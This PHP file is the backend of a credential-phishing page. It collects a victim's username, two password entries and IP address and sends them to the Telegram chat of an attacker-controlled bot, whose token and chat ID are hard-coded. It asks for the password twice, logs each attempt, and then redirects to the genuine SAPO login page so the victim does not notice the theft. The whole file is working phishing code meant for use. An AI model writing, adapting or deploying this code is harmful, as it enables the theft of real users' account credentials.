<?php
// Must be the very first thing in file
session_start();

// Debug: log each request
file_put_contents(__DIR__ . '/debug_attempts.log', 
    date('Y-m-d H:i:s') . " - SessionID: " . session_id() . " - Before increment attempts: " . ($_SESSION['password_attempts'] ?? 'none') . "\n", 
    FILE_APPEND
);

// Increment attempt counter
if (!isset($_SESSION['password_attempts'])) {
    $_SESSION['password_attempts'] = 1;
} else {
    $_SESSION['password_attempts']++;
}

// Debug after increment
file_put_contents(__DIR__ . '/debug_attempts.log', 
    date('Y-m-d H:i:s') . " - After increment attempts: " . $_SESSION['password_attempts'] . "\n", 
    FILE_APPEND
);

// Collect data
$username  = isset($_POST['username']) ? trim($_POST['username']) : 'N/A';
$password1 = isset($_POST['password1']) ? trim($_POST['password1']) : '';
$password2 = isset($_POST['password2']) ? trim($_POST['password2']) : '';
$ip = $_SERVER['REMOTE_ADDR'] ?? 'Unknown';

// Send to Telegram
$botToken = '8024281544:AAHo40hPBYBYAZeFhSLGDsdgVkz5Xe4TyiM';
$chatId   = '7523003121';
$message = "Attempt " . $_SESSION['password_attempts'] . "\n";
$message .= "Username: $username\n";
$message .= "Password1: " . ($password1 !== '' ? $password1 : '[none]') . "\n";
$message .= "Password2: " . ($password2 !== '' ? $password2 : '[none]') . "\n";
$message .= "IP: $ip";

$telegramUrl = "https://api.telegram.org/bot$botToken/sendMessage";
$postFields = [
    'chat_id' => $chatId,
    'text'    => $message,
];

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $telegramUrl);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, $postFields);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_exec($ch);
curl_close($ch);

// If this is 2nd attempt or more, redirect
if ($_SESSION['password_attempts'] >= 2) {
    // reset session for next time
    session_destroy();
    header("Location: https://login.sapo.pt/jsdisabled");
    exit;
}

// On first attempt: no redirect, maybe just stop script
exit;
